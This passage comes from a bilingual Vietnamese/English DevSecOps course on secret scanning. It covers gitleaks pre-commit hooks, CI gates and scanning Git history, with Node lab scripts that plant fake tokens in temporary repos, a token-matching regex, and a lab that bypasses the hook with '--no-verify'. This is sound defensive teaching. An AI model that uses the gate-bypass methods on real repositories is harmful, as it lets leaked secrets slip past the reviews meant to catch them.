<p>Liên tưởng: bạn mời thợ vào nhà vì tin tên công ty, nhưng người tới cầm theo máy chụp chìa khoá.</p>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">1</span><span class="lz-t">Script bị sửa</span><span class="lz-d">Địa chỉ tải vẫn thế, nội dung đã khác.</span></div>
<div class="lz-step"><span class="lz-k">2</span><span class="lz-t">CI tải về và chạy</span><span class="lz-d">Script đọc được biến môi trường của job.</span></div>
<div class="lz-step"><span class="lz-k">3</span><span class="lz-t">Bí mật bị gửi ra ngoài</span><span class="lz-d">Không có commit nào chứa chúng, nên quét repo không thấy.</span></div>
<div class="lz-step"><span class="lz-k">4</span><span class="lz-t">Xoay toàn bộ</span><span class="lz-d">Đã lộ thì thu hồi, không chờ xem có ai dùng chưa.</span></div></div>
<p>Hai bài học cho đường ống của bạn:</p>
<ul>
<li><strong>Thứ tải từ internet vào CI là chuỗi cung ứng.</strong> Vì thế <code>secret-scan.yml</code> ghim đúng phiên bản gitleaks và ghi sẵn mã SHA256 <em>trong repo</em>, rồi chạy <code>sha256sum -c</code> trước khi giải nén. Tệp trên máy chủ bị tráo thì mã không khớp, bước dừng và tệp không được chạy. Giới hạn: checksum chỉ chứng minh “đúng tệp tôi đã ghim”, không chứng minh tệp đó vô hại.</li>
<li><strong>Đã lộ thì thu hồi.</strong> Cùng nguyên tắc với CI đỏ vì bí mật: xoá dòng mã hay xoá log không lấy lại được giá trị đã ra ngoài (<a href="/courses/devsecops/learn?lessonSlug=dso-2-5-lo-roi">bài 2.5</a>).</li></ul>
<h3>Tốc độ: hook chậm là hook bị bỏ qua</h3>
<p>Câu hỏi đúng là: thời gian của hook tăng theo cái gì? <code>06-toc-do.mjs</code> đo năm kiểu quét, rồi thử một cờ “tăng tốc”:</p>
<pre><code class="language-javascript">// Đo THẬT thời gian của hook và của vài kiểu quét khác. Trung vị 5 lần chạy.
import { repo, run, rand } from './lib.mjs';

const median = (dir, args) =&gt; {
  const times = [];
  for (let i = 0; i &lt; 5; i++) {
    const t = performance.now();
    const r = run(dir, 'gitleaks', ...args, '--no-banner', '--log-level', 'error');
    if (r.status !== 0) throw new Error(&#96;exit &#36;{r.status}: &#36;{r.stderr}&#96;);
    times.push(performance.now() - t);
  }
  return &#96;&#36;{(times.sort((a, b) =&gt; a - b)[2] / 1000).toFixed(2)} s&#96;;
};
const code = (lines) =&gt; Array.from({ length: lines }, (_, i) =&gt; &#96;export const room_&#36;{i} = 'LAB-&#36;{i % 997}';&#96;).join('&#92;n') + '&#92;n';

const r = repo('dso22-speed');
r.write('.gitignore', 'dist/&#92;n');
for (let i = 0; i &lt; 200; i++) r.write(&#96;src/f&#36;{i}.js&#96;, code(100));
r.commit('200 files');
for (let i = 0; i &lt; 3000; i++) r.write(&#96;dist/chunk&#36;{i % 100}/f&#36;{i}.js&#96;, code(100));

const staged = ['git', '--pre-commit', '--staged'];
console.log('lượt quét                                      trung vị');
r.write('src/f1.js', code(101)); r.git('add', 'src/f1.js');
console.log(&#96;hook: thêm 1 dòng                              &#36;{median(r.dir, staged)}&#96;);
r.write('data/seed.js', code(100000)); r.git('add', 'data/seed.js');
console.log(&#96;hook: thêm tệp seed 100000 dòng                &#36;{median(r.dir, staged)}&#96;);
r.git('rm', '-qf', '--cached', 'data/seed.js');
console.log(&#96;hook: bỏ tệp seed khỏi phần đã add             &#36;{median(r.dir, staged)}&#96;);
console.log(&#96;gitleaks dir . (đọc CẢ dist/ đã ignore)        &#36;{median(r.dir, ['dir', '.'])}&#96;);
console.log(&#96;gitleaks git . (lịch sử)                       &#36;{median(r.dir, ['git', '.'])}&#96;);

// Cái giá của --max-target-megabytes: nhanh hơn vì BỎ QUA tệp lớn
const big = repo('dso22-big');
big.write('a.txt', 'a&#92;n'); big.commit('init');
big.write('dump.sql', &#96;-- token &#36;{'gh' + 'p_' + rand(36)}&#92;n&#96; + code(60000));
big.git('add', '-A');
const count = (...extra) =&gt; run(big.dir, 'gitleaks', ...staged, ...extra, '--no-banner', '--log-level', 'error').status;
console.log(&#96;&#92;ntệp &#36;{(code(60000).length / 1e6).toFixed(1)} MB có token, hook mặc định:       exit &#36;{count()}&#96;);
console.log(&#96;cùng tệp, thêm --max-target-megabytes 1:       exit &#36;{count('--max-target-megabytes', '1')}&#96;);</code></pre>
<pre><code class="language-bash">node chay/dso-2-2-pre-commit/06-toc-do.mjs</code></pre>
<div class="out">lượt quét                                      trung vị
hook: thêm 1 dòng                              0.04 s
hook: thêm tệp seed 100000 dòng                0.66 s
hook: bỏ tệp seed khỏi phần đã add             0.04 s
gitleaks dir . (đọc CẢ dist/ đã ignore)        1.12 s
gitleaks git . (lịch sử)                       0.07 s

tệp 2.2 MB có token, hook mặc định:       exit 1
cùng tệp, thêm --max-target-megabytes 1:       exit 0</div>
<p>Đây là một lần chạy trên máy soạn (macOS arm64); máy bạn sẽ khác. Điều đáng rút ra là quan hệ giữa các dòng:</p>
<ul>
<li>Hook tăng theo <strong>lượng đang commit</strong>. Thêm một dòng thì gần như tức thì, thêm tệp dữ liệu lớn thì chậm hẳn.</li>
<li><code>gitleaks dir .</code> đọc cả thư mục <code>dist/</code> (kết quả build) dù Git đã ignore. Đừng đặt nó vào hook. Riêng <code>node_modules</code> thì allow-list mặc định bỏ qua, nên đừng tưởng lệnh này đã soi nó.</li>
<li>Quét lịch sử tăng theo số commit; kho thử này chỉ có một commit nên nhanh. Số đo trên kho 20000 commit ở <a href="/courses/devsecops/learn?lessonSlug=dso-1-2-ban-do">bài 1.2</a>.</li>
<li><code>--max-target-megabytes 1</code> làm tệp lớn bị bỏ qua, và token trong đó đi theo: mã thoát từ 1 (có rò rỉ) thành 0.</li></ul>
<p>Hook chậm thì sửa theo thứ tự: đừng commit tệp sinh tự động và tệp dữ liệu lớn; chuyển việc nặng (quét lịch sử, test) sang CI; chỉ sau đó mới cân nhắc bỏ qua tệp theo đường dẫn, có ghi lý do.</p>
<h3>Hook kêu rồi thì làm gì</h3>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">1</span><span class="lz-t">Đọc RuleID, File, Line</span><span class="lz-d">Đừng dán giá trị vào chat để hỏi.</span></div>
<div class="lz-step"><span class="lz-k">2</span><span class="lz-t">Thật hay nhầm?</span><span class="lz-d">Giá trị này có mở được cái gì không?</span></div>
<div class="lz-step"><span class="lz-k">3a · thật</span><span class="lz-t">Chuyển ra khỏi mã</span><span class="lz-d">Đưa vào biến môi trường, <code>git add</code> lại. Đã từng đẩy lên thì thu hồi.</span></div>
<div class="lz-step"><span class="lz-k">3b · nhầm</span><span class="lz-t">Ngoại lệ hẹp</span><span class="lz-d">Thêm ca thử, sửa allow-list trong PR riêng, để người khác duyệt.</span></div></div>
<h3>Ở công ty làm thế nào</h3>
<p>Tuần đầu ở dự án, intern DevOps thường được giao việc kiểu: “repo này chưa chặn bí mật, em dựng thử”. Làm theo trình tự ít gây sốc:</p>
<ul>
<li>Quét toàn lịch sử trước (dùng lệnh đủ cờ ở mục “Cổng CI”), <em>báo riêng</em> cho người hướng dẫn. Không dán kết quả vào kênh chung, không tự thử khoá tìm được.</li>
<li>Bật CI ở chế độ chỉ chặn commit mới của PR; nợ cũ ghi baseline và có người nhận (bài 1.3).</li>
<li>Thêm hook cho máy dev sau, kèm một dòng cài đặt trong README và trong script khởi tạo dự án.</li>
<li>Ghi sẵn cách xử lý khi kêu nhầm: ai duyệt ngoại lệ, trả lời trong bao lâu.</li></ul>
<p>Ở đội nghiêm túc, <strong>security champion</strong> (đầu mối bảo mật của đội) giữ <code>.gitleaks.toml</code>, CI dùng đúng phiên bản công cụ đã ghim, và lượt đỏ/xanh được lưu làm bằng chứng cho checklist bảo mật của khách. Khách dùng Jenkins, GitLab CI hay Azure Pipelines thì giữ nguyên <code>ci-scan.sh</code>, chỉ đổi cách lấy hai mã commit của base và head (<a href="/courses/devsecops/learn?lessonSlug=dso-8-8-jenkins-gitlab-azure">bài 8.8</a>).</p>
<p><strong>Về công cụ:</strong> README của gitleaks (đọc ngày 08/12/2026) ghi dự án đã hoàn tất tính năng, sau này chỉ còn bản vá bảo mật, và tác giả chuyển sang Betterleaks. Bản 8.30.1 vẫn dùng tốt để học. Vì phần của bạn là script, ca thử và quy trình, đổi máy quét sau này chỉ cần chạy lại ca thử xem còn đúng không.</p>
<h3>cuongthai.com: cần tới đâu là đủ</h3>
<div class="note-ct">cuongthai.com giữ bí mật trong tệp env trên VPS, GitHub Actions chỉ chạy lint và typecheck, deploy bằng <code>deploy-nha.sh</code>. Với một người đẩy thẳng lên nhánh chính, CI chỉ đỏ <em>sau khi</em> commit đã lên GitHub. Nghĩa là với dự án một người, hook trên máy là lớp duy nhất trong hai lớp của bài này ngăn được trước khi lộ.</div>
<p>Với một VPS và một người, mức vừa đủ là: hook thuần Git (vài dòng, không cần Python) cộng một job quét trên GitHub Actions. Khung pre-commit đáng dùng khi repo có nhiều người, nhiều ngôn ngữ, nhiều hook cần ghim phiên bản. CODEOWNERS và required check chỉ có ý nghĩa khi có người thứ hai duyệt.</p>
<h3>Phỏng vấn viên sẽ hỏi</h3>
<p><strong>Intern/fresher — “Đã có hook pre-commit, vì sao vẫn cần quét trong CI?”</strong> Trả lời mẫu: hook chạy trên máy cá nhân, bỏ qua được bằng <code>--no-verify</code>, và bản clone mới có thể chưa cài; CI chạy ở nơi chung và gắn được làm điều kiện gộp. <em>Đào sâu:</em> “CI đỏ vì có bí mật thì sửa commit là xong chứ?” Không: giá trị đã lên máy chủ, phải thu hồi. <em>Lỗi hay gặp:</em> “CI thay được hook.” CI không ngăn được bí mật rời máy.</p>
<p><strong>Intern/fresher — “Máy quét kêu nhầm một dữ liệu test, em làm gì?”</strong> Trả lời mẫu: xác nhận nó thật sự giả, thêm ngoại lệ hẹp nhất (quy tắc + đường dẫn + giá trị), ghi lý do, nhờ duyệt. <em>Đào sâu:</em> “Sao không ignore cả thư mục test?” Vì khoá thật cũng hay lọt vào đó. <em>Lỗi hay gặp:</em> “Dùng <code>--no-verify</code> cho nhanh.”</p>
<p><strong>1–2 năm — “Cổng quét bí mật của bạn bị chính người viết PR vô hiệu hoá bằng cách nào?”</strong> Trả lời mẫu: sửa cấu hình, thêm chú thích bỏ qua, thêm tệp ignore, hoặc sửa workflow. Phòng: lấy cấu hình từ base, bỏ qua chú thích, CODEOWNERS cho các tệp đó. <em>Đào sâu:</em> “Lấy cấu hình từ base đã đủ chưa?” Chưa, vì script và workflow vẫn thuộc PR. <em>Lỗi hay gặp:</em> coi “job xanh” là bằng chứng.</p>
<p><strong>3+ năm — “Triển khai quét bí mật cho nhiều repo mà đội không tắt nó.”</strong> Trả lời mẫu: một workflow dùng chung, ghim phiên bản; chặn lỗi mới, nợ cũ có chủ; bộ ca thử cho quy tắc chạy mỗi khi nâng công cụ; kênh xin ngoại lệ trả lời nhanh; đo số lần kêu nhầm. <em>Đào sâu:</em> “Làm sao biết cổng còn hoạt động?” Định kỳ cài một bí mật giả (canary) và xem nó có đỏ. <em>Lỗi hay gặp:</em> bật mọi thứ ở chế độ chặn ngay ngày đầu.</p>
<h3>🧪 Thực hành (15–20 phút)</h3>
<div class="callout ok"><ol>
<li>Trong <code>gitleaks.toml</code>, đổi <code>{6,})@</code> thành <code>{5,})@</code> rồi chạy <code>02-quy-tac.mjs</code>. Nói được bạn vừa được gì và có thể phải trả gì. Xong đổi lại.</li>
<li>Xoá dòng <code>condition = "AND"</code>, chạy <code>03-ngoai-le.mjs</code>, so dòng C với dòng B. Thêm lại dòng đó.</li>
<li>Tạo kho thử và bật cổng:
<pre><code class="language-bash">git init -b main tmp/thu &amp;&amp; cd tmp/thu
mkdir -p .githooks scripts
cp ../../chay/dso-2-2-pre-commit/pre-commit .githooks/
cp ../../chay/dso-2-2-pre-commit/gitleaks.toml .gitleaks.toml
cp ../../chay/dso-2-2-pre-commit/ci-scan.sh scripts/
chmod +x .githooks/pre-commit scripts/ci-scan.sh
git config core.hooksPath .githooks
git add -A &amp;&amp; git commit -m "chore: secret gate"
base=$(git rev-parse HEAD)</code></pre></li>
<li>Sinh một token giả, thử commit, rồi lách bằng <code>--no-verify</code>, xoá tệp và cho cổng CI chấm:
<pre><code class="language-bash">node -e 'console.log(&#96;const t = "&#36;{"gh" + "p_" + require("crypto").randomBytes(18).toString("hex")}";&#96;)' &gt; leak.js
git add leak.js
git commit -m "feat: leak"; echo $?
git commit -m "feat: leak" --no-verify; echo $?
git rm -q leak.js &amp;&amp; git commit -m "fix: remove"
./scripts/ci-scan.sh "$base" "$(git rev-parse HEAD)"; echo $?</code></pre></li></ol>
<p><strong>Đạt khi:</strong> bước 1 in <code>9/9 ca đúng kỳ vọng</code>; bước 2 dòng C thành “lọt lọt lọt CHẶN”; bước 4 in lần lượt mã 1, 0, và 7 ở <code>ci-scan.sh</code> dù tệp đã bị xoá. Kho thử không bao giờ đẩy lên đâu.</p></div>
<h3>🗂 Thuật ngữ trong bài</h3>
<div class="kv-grid"><div class="kv"><span class="k">pre-commit hook (móc trước commit)</span><span class="v">Script Git chạy trước khi tạo commit; thoát khác 0 thì commit bị huỷ.</span></div>
<div class="kv"><span class="k">pre-commit framework (khung pre-commit)</span><span class="v">Công cụ cài và chạy hook theo tệp <code>.pre-commit-config.yaml</code>.</span></div>
<div class="kv"><span class="k">Staging area / index (khu chờ)</span><span class="v">Nội dung sẽ vào commit kế tiếp.</span></div>
<div class="kv"><span class="k">Allow-list (danh sách cho phép)</span><span class="v">Điều kiện để máy quét bỏ qua một phát hiện.</span></div>
<div class="kv"><span class="k">Entropy (độ hỗn loạn)</span><span class="v">Điểm đo một chuỗi trông ngẫu nhiên tới đâu.</span></div>
<div class="kv"><span class="k">False positive (dương tính giả)</span><span class="v">Cảnh báo kêu mà thật ra không có vấn đề.</span></div>
<div class="kv"><span class="k">Fail closed (hỏng thì chặn)</span><span class="v">Cổng không chạy được thì không cho đi qua.</span></div>
<div class="kv"><span class="k">Required check (kiểm tra bắt buộc)</span><span class="v">Job phải xanh thì mới gộp được PR.</span></div></div>
<h3>📌 Tóm tắt</h3>
<ul>
<li>Hook pre-commit là lớp ngăn bí mật rời máy; nó quét khu chờ và phải chặn cả khi công cụ hỏng.</li>
<li>Khung pre-commit khai hook bằng YAML, nên ghim <code>rev</code> theo SHA; hook gitleaks của nó chỉ soi khu chờ, kể cả khi chạy <code>--all-files</code>.</li>
<li>Quy tắc riêng phải có ca thử, và nhớ rằng <code>useDefault</code> kèm cả đường dẫn bị bỏ qua: xanh không có nghĩa là đã soi mọi tệp.</li>
<li>Allow-list mặc định ghép tiêu chí bằng OR; ngoại lệ hẹp phải ghi <code>AND</code> và <code>targetRules</code>.</li>
<li><code>--no-verify</code>, clone mới, merge, sửa trên web đều vượt hook, nên CI quét lại bằng cấu hình của nhánh đích.</li>
<li>Hook nhanh vì chỉ đọc phần đang commit; bài tiếp theo (<a href="/courses/devsecops/learn?lessonSlug=dso-2-3-quet-lich-su">2.3</a>) quét cả lịch sử.</li></ul>
<a class="link-card" href="https://github.com/gitleaks/gitleaks" target="_blank" rel="noopener">
  <span class="lc-ico">🔎</span>
  <span class="lc-body"><span class="lc-title">gitleaks — README</span><span class="lc-sub">Cấu hình, allow-list, mã thoát, hook cho pre-commit, và thông báo về tình trạng dự án.</span></span>
</a>
<a class="link-card" href="https://pre-commit.com/" target="_blank" rel="noopener">
  <span class="lc-ico">🪝</span>
  <span class="lc-body"><span class="lc-title">pre-commit framework</span><span class="lc-sub">Cú pháp .pre-commit-config.yaml, install, autoupdate --freeze, SKIP.</span></span>
</a>
<a class="link-card" href="https://git-scm.com/docs/githooks" target="_blank" rel="noopener">
  <span class="lc-ico">📘</span>
  <span class="lc-body"><span class="lc-title">Git — githooks</span><span class="lc-sub">Hook nào chạy lúc nào, và hook nào --no-verify bỏ qua được.</span></span>
</a>
<a class="link-card" href="https://github.com/gitleaks/gitleaks/blob/v8.30.1/config/gitleaks.toml" target="_blank" rel="noopener">
  <span class="lc-ico">🧾</span>
  <span class="lc-body"><span class="lc-title">gitleaks 8.30.1 — config/gitleaks.toml</span><span class="lc-sub">Bộ quy tắc mặc định và danh sách đường dẫn bị bỏ qua khi bạn đặt useDefault.</span></span>
</a>
<a class="link-card" href="https://about.codecov.io/security-update/" target="_blank" rel="noopener">
  <span class="lc-ico">🚨</span>
  <span class="lc-body"><span class="lc-title">Codecov — Bash Uploader security update</span><span class="lc-sub">Thông báo chính thức về script bị sửa năm 2021: chuyện gì xảy ra và khách hàng phải làm gì.</span></span>
</a>
<a class="link-card" href="https://docs.github.com/en/actions/reference/security/secure-use" target="_blank" rel="noopener">
  <span class="lc-ico">🔐</span>
  <span class="lc-body"><span class="lc-title">GitHub Docs — Secure use reference</span><span class="lc-sub">Quyền tối thiểu, ghim action theo SHA, CODEOWNERS cho workflow.</span></span>
</a>
</div>
`,
    },
    {
      title: "2.3 — Scanning history and verified secrets with TruffleHog|||2.3 — Quét lịch sử và bí mật đã xác thực với TruffleHog",
      slug: "dso-2-3-quet-lich-su",
      type: "LESSON",
      isFreePreview: true,
      description: "Quét bí mật trong lịch sử Git, wiki, issue và image, hiểu verified/unknown/unverified của TruffleHog, và dựng lượt quét không xanh giả.",
      content: `
<div class="ml-en">
<span class="eyebrow">Chapter 2 · Lesson 2.3 · Scanning history and verifying secrets</span>
<h2>Deleting a file does not delete a secret, and "no verified results" does not mean clean</h2>
<p class="lead">The hook from lesson 2.2 only reads what you are <em>about to</em> commit. This lesson goes back in time and outside the source code: it scans <strong>Git history</strong>, wikis, issues and images, then uses <strong>TruffleHog</strong> to ask the provider whether a key is still alive. Afterwards you can pick a scan command with the right scope, read the three result types, and build a scheduled scan that does not go falsely green.</p>

<h3>What you already know, and where this lesson goes</h3>
<div class="callout ok"><p>↪ Covered in <a href="/courses/git/learn?lessonSlug=git-8-3-go-bi-mat">Git 8.3</a> and <a href="/courses/web-security/learn?lessonSlug=sec-7-2-git">Web Security 7.2</a>: a pushed secret is a leaked secret; rotate (replace) the key first, rewrite history afterwards. Searching history by hand for a string (the pickaxe) is in <a href="/courses/git/learn?lessonSlug=git-2-3-blame-va-pickaxe">Git 2.3</a>. This lesson does not teach history cleanup again.</p></div>
<p>The new work is <strong>finding everything</strong> and <strong>classifying it correctly</strong>. Imagine you wrote the safe's password on the office noticeboard and then wiped it. The board is clean now, but whoever took a photo still has it. Git takes a photo at every commit, and every clone carries the whole album.</p>
<div class="kv-grid"><div class="kv"><span class="k">Ref (a named pointer)</span><span class="v">Branch, tag, stash: names that point at a commit.</span></div><div class="kv"><span class="k">Object (git object)</span><span class="v">What Git really stores: file content (blob), directory (tree), commit, tag.</span></div><div class="kv"><span class="k">Unreachable commit</span><span class="v">A commit no ref points to any more, which may still be in the repository.</span></div><div class="kv"><span class="k">Verification</span><span class="v">The scanner tries the found key against its provider to learn whether it still works.</span></div></div>

<h3>An old commit is still a secret: where one key travels</h3>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">Monday</span><span class="lz-t">The key is committed</span><span class="lz-d">A LabFlow teammate pastes a key into <code>uploader.js</code> and pushes.</span></div><div class="lz-step"><span class="lz-k">Monday, 5 minutes later</span><span class="lz-t">Deleted and committed</span><span class="lz-d">The current files are clean. The old commit keeps its content.</span></div><div class="lz-step"><span class="lz-k">All week</span><span class="lz-t">Copies spread</span><span class="lz-d">Teammates pull, CI clones, someone forks. Each keeps the old commit.</span></div><div class="lz-step"><span class="lz-k">Months later</span><span class="lz-t">The repo goes public</span><span class="lz-d">The course project becomes a job portfolio. The history goes public too.</span></div></div>
<p><strong>What if the repository is private?</strong> Fewer people can read it, but not zero: everyone with read access, every machine that ever cloned it, every tool granted access. On an outsourcing project people join and leave the team all the time, and each of them has cloned it.</p>

<h3>Try it, step 1: six hiding places, four kinds of scan</h3>
<p>You need gitleaks 8.30.1, git and Node 22 from <a href="/courses/devsecops/learn?lessonSlug=dso-0-1-lab">lab 0.1</a>. Create a folder <code>dso23/</code>, copy the files below into it, and always run commands from its parent folder. Every token is <strong>fake</strong>, generated at run time, and lives in <code>tmp/dso23/</code>. The shared file:</p>
<p>📄 <code>dso23/lib.mjs</code></p>
<pre><code class="language-javascript">// Shared helpers: temp git repos in tmp/, FAKE tokens made at run time, REAL git and gitleaks.
import fs from 'node:fs';
import path from 'node:path';
import crypto from 'node:crypto';
import { spawnSync } from 'node:child_process';

const ABC = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789';
export const rand = (n) =&gt; Array.from({ length: n }, () =&gt; ABC[crypto.randomInt(ABC.length)]).join('');
export const fakeToken = () =&gt; 'gh' + 'p_' + rand(36);

// Ignore your own git config so results match on every machine
const env = {
  ...process.env, GIT_CONFIG_GLOBAL: '/dev/null', GIT_CONFIG_NOSYSTEM: '1',
  GIT_AUTHOR_NAME: 'lab', GIT_AUTHOR_EMAIL: 'lab@example.invalid',
  GIT_COMMITTER_NAME: 'lab', GIT_COMMITTER_EMAIL: 'lab@example.invalid',
};
export const run = (cwd, cmd, args, input) =&gt; spawnSync(cmd, args, { cwd, env, input, encoding: 'utf8' });

export function repo(name) {
  const dir = path.resolve('tmp', 'dso23', name);
  fs.rmSync(dir, { recursive: true, force: true });
  fs.mkdirSync(dir, { recursive: true });
  const git = (...a) =&gt; {
    const r = run(dir, 'git', a);
    if (r.status !== 0) throw new Error(&#96;git &#36;{a.join(' ')}: &#36;{r.stderr}&#96;);
    return r.stdout.trim();
  };
  const write = (file, text) =&gt; fs.writeFileSync(path.join(dir, file), text);
  const commit = (message) =&gt; { git('add', '-A'); git('commit', '-qm', message); };
  git('init', '-q', '-b', 'main');
  return { dir, git, write, commit };
}

// Run gitleaks, return findings. Exit: 0 = nothing, 7 = found, anything else = broken
export function leaks(cwd, args, input) {
  const r = run(cwd, 'gitleaks', [...args, '--redact', '--no-banner', '--exit-code', '7',
    '--log-level', 'error', '--report-format', 'json', '--report-path', '-'], input);
  if (![0, 7].includes(r.status)) throw new Error(&#96;gitleaks exit &#36;{r.status}: &#36;{r.stderr}&#96;);
  return JSON.parse(r.stdout || '[]');
}</code></pre>
<p>The first script hides six tokens in six kinds of place and scans four ways. <code>dir</code> reads files on disk. <code>git</code> reads history through <code>git log</code>. The <code>--log-opts</code> flag passes arguments to <code>git log</code>, here limiting it to <code>HEAD</code> (the current branch). The program prints Vietnamese labels: "chỗ giấu" means hiding place, "THẤY" means found.</p>
<p>📄 <code>dso23/01-lich-su.mjs</code></p>
<pre><code class="language-javascript">// Six places hiding FAKE tokens in a LabFlow repo, then ask: which scan sees which place?
import path from 'node:path';
import { repo, run, leaks, fakeToken } from './lib.mjs';

const r = repo('labflow');
const secretFile = (name) =&gt; r.write(name, &#96;export const TOKEN = "&#36;{fakeToken()}";&#92;n&#96;);

r.write('app.js', 'export const ok = true;&#92;n'); r.commit('init');

// 1) still in a current file
secretFile('now.js'); r.commit('add deploy helper');
// 2) committed, then removed in a later commit
secretFile('removed.js'); r.commit('add uploader');
r.git('rm', '-q', 'removed.js'); r.commit('remove uploader');
// 3) on another branch, not merged
r.git('switch', '-qc', 'feature/iot'); secretFile('branch.js'); r.commit('iot draft'); r.git('switch', '-q', 'main');
// 4) pasted into a COMMIT MESSAGE, in no file
r.write('note.txt', 'x&#92;n'); r.commit(&#96;debug with token &#36;{fakeToken()}&#96;);
// 5) deleted branch: the commit survives only in this machine reflog
r.git('switch', '-qc', 'tmp-spike'); secretFile('deleted-branch.js'); r.commit('spike'); r.git('switch', '-q', 'main');
r.git('branch', '-qD', 'tmp-spike');
// 6) git stash: shelved work, on no branch
secretFile('stashed.js'); r.git('add', 'stashed.js'); r.git('stash', 'push', '-q');

const places = ['now.js', 'removed.js', 'branch.js', 'commit message', 'deleted-branch.js', 'stashed.js'];
const files = (found) =&gt; new Set(found.map((f) =&gt; path.basename(f.File)));

const scans = {
  'dir': files(leaks(r.dir, ['dir', '.'])),
  'git HEAD': files(leaks(r.dir, ['git', '.', '--log-opts=HEAD'])),
  'git': files(leaks(r.dir, ['git', '.'])),
};
// A fresh clone of this repo (like a CI machine or a teammate)
run(path.dirname(r.dir), 'git', ['clone', '-q', '--no-local', r.dir, 'labflow-clone']);
scans['git (clone)'] = files(leaks(path.join(path.dirname(r.dir), 'labflow-clone'), ['git', '.']));

const names = Object.keys(scans);
console.log('chỗ giấu'.padEnd(20) + names.map((n) =&gt; n.padEnd(13)).join(''));
for (const p of places) console.log(p.padEnd(20) + names.map((n) =&gt; (scans[n].has(p) ? 'THẤY' : '-').padEnd(13)).join(''));

// Two things the scans above skip: read messages separately, and ask git for orphaned commits
const msg = leaks(r.dir, ['stdin'], r.git('log', '--branches', '--format=%B')).length;
console.log(&#96;&#92;ntoken tìm được trong lời nhắn commit (git log --format=%B | gitleaks stdin): &#36;{msg}&#96;);
const lost = r.git('fsck', '--unreachable', '--no-reflogs').split('&#92;n').filter((l) =&gt; l.includes(' commit ')).length;
console.log(&#96;commit không còn ref nào trỏ tới (git fsck --unreachable --no-reflogs): &#36;{lost}&#96;);</code></pre>
<pre><code class="language-bash">node dso23/01-lich-su.mjs</code></pre>
<div class="out">chỗ giấu            dir          git HEAD     git          git (clone)
now.js              THẤY         THẤY         THẤY         THẤY
removed.js          -            THẤY         THẤY         THẤY
branch.js           -            -            THẤY         THẤY
commit message      -            -            -            -
deleted-branch.js   -            -            -            -
stashed.js          -            -            THẤY         -

token tìm được trong lời nhắn commit (git log --format=%B | gitleaks stdin): 1
commit không còn ref nào trỏ tới (git fsck --unreachable --no-reflogs): 1</div>
<p>Read the table by column. <code>dir</code> only sees files that still exist. <code>git HEAD</code> also sees the deleted file but is blind to other branches. Unrestricted <code>git</code> (gitleaks 8.30.1 on the authoring machine) sees other branches and the stash. A fresh clone does not receive your stash.</p>
<p>The two rows of pure <code>-</code> matter most. A token in a <strong>commit message</strong> is not part of any file change, so you must feed messages to the scanner separately with <code>gitleaks stdin</code> (read text from standard input). A token on a <strong>deleted branch</strong> becomes an unreachable commit that none of the scans above visits. The last two output lines count tokens found in commit messages and commits no ref points to.</p>
<div class="lz-stack"><div class="lz-layer"><span class="lz-k">gitleaks dir</span><span class="lz-v">Files on disk, including uncommitted ones. No past.</span></div><div class="lz-layer"><span class="lz-k">git log of one branch</span><span class="lz-v">That branch's past. Right for a PR gate, too little for an inventory.</span></div><div class="lz-layer"><span class="lz-k">git log of all refs</span><span class="lz-v">Every branch and tag present in this clone.</span></div><div class="lz-layer"><span class="lz-k">all objects</span><span class="lz-v">Orphans too, but only in the repository you are reading.</span></div><div class="lz-layer"><span class="lz-k">outside this repository</span><span class="lz-v">Forks, other people's clones, wiki, issues, images, CI logs.</span></div></div>

<h3>Try it, step 2: what Git still holds outside branches and tags</h3>
<p>The code below is <strong>home-made</strong>, not TruffleHog. It asks Git for every object (<code>git cat-file --batch-all-objects</code>) and searches each one. Then it cleans up locally so you can see how far cleanup reaches. The labels mean: distinct tokens; in files reachable from a branch or tag; in messages reachable from a branch or tag; in files outside every branch and tag (stash, deleted branch).</p>
<p>📄 <code>dso23/02-moi-object.mjs</code></p>
<pre><code class="language-javascript">// HOME-MADE (not TruffleHog or gitleaks): read EVERY object git holds, orphans included.
// Run after 01-lich-su.mjs (reuses tmp/dso23/labflow).
import path from 'node:path';
import { run } from './lib.mjs';

const dir = path.resolve('tmp/dso23/labflow');
const git = (...a) =&gt; run(dir, 'git', a).stdout;
const lines = (s) =&gt; s.trim().split('&#92;n').filter(Boolean);

// objects reachable from branches/tags (what a clone receives)
const fromRefs = new Set(lines(git('rev-list', '--objects', '--branches', '--tags')).map((l) =&gt; l.split(' ')[0]));
const TOKEN = new RegExp('gh' + 'p_[A-Za-z0-9]{36}', 'g');

function scanAllObjects() {
  const seen = new Map(); // token -&gt; where it was seen
  for (const line of lines(git('cat-file', '--batch-all-objects', '--batch-check'))) {
    const [id, type] = line.split(' ');
    if (type !== 'blob' &amp;&amp; type !== 'commit') continue;
    for (const token of git('cat-file', '-p', id).match(TOKEN) ?? []) {
      const place = { type, reachable: fromRefs.has(id) };
      const old = seen.get(token);
      if (!old || (!old.reachable &amp;&amp; place.reachable)) seen.set(token, place);
    }
  }
  const all = [...seen.values()];
  const count = (type, reachable) =&gt; all.filter((p) =&gt; p.type === type &amp;&amp; p.reachable === reachable).length;
  console.log(&#96;  token khác nhau: &#36;{all.length}&#96;);
  console.log(&#96;  trong tệp, còn nhánh/tag trỏ tới     : &#36;{count('blob', true)}&#96;);
  console.log(&#96;  trong lời nhắn, còn nhánh/tag trỏ tới: &#36;{count('commit', true)}&#96;);
  console.log(&#96;  ngoài nhánh/tag (stash, nhánh đã xoá): &#36;{count('blob', false)}&#96;);
}

console.log('TỰ VIẾT — quét mọi object trong .git của máy này');
scanAllObjects();

// Local cleanup shows: objects vanish on THIS machine, not in other clones or servers
git('stash', 'clear');
git('reflog', 'expire', '--expire=now', '--all');
git('gc', '--quiet', '--prune=now');
console.log('&#92;nsau stash clear + reflog expire + gc --prune=now');
scanAllObjects();</code></pre>
<pre><code class="language-bash">node dso23/02-moi-object.mjs   # run after 01</code></pre>
<div class="out">TỰ VIẾT — quét mọi object trong .git của máy này
  token khác nhau: 6
  trong tệp, còn nhánh/tag trỏ tới     : 3
  trong lời nhắn, còn nhánh/tag trỏ tới: 1
  ngoài nhánh/tag (stash, nhánh đã xoá): 2

sau stash clear + reflog expire + gc --prune=now
  token khác nhau: 4
  trong tệp, còn nhánh/tag trỏ tới     : 3
  trong lời nhắn, còn nhánh/tag trỏ tới: 1
  ngoài nhánh/tag (stash, nhánh đã xoá): 0</div>
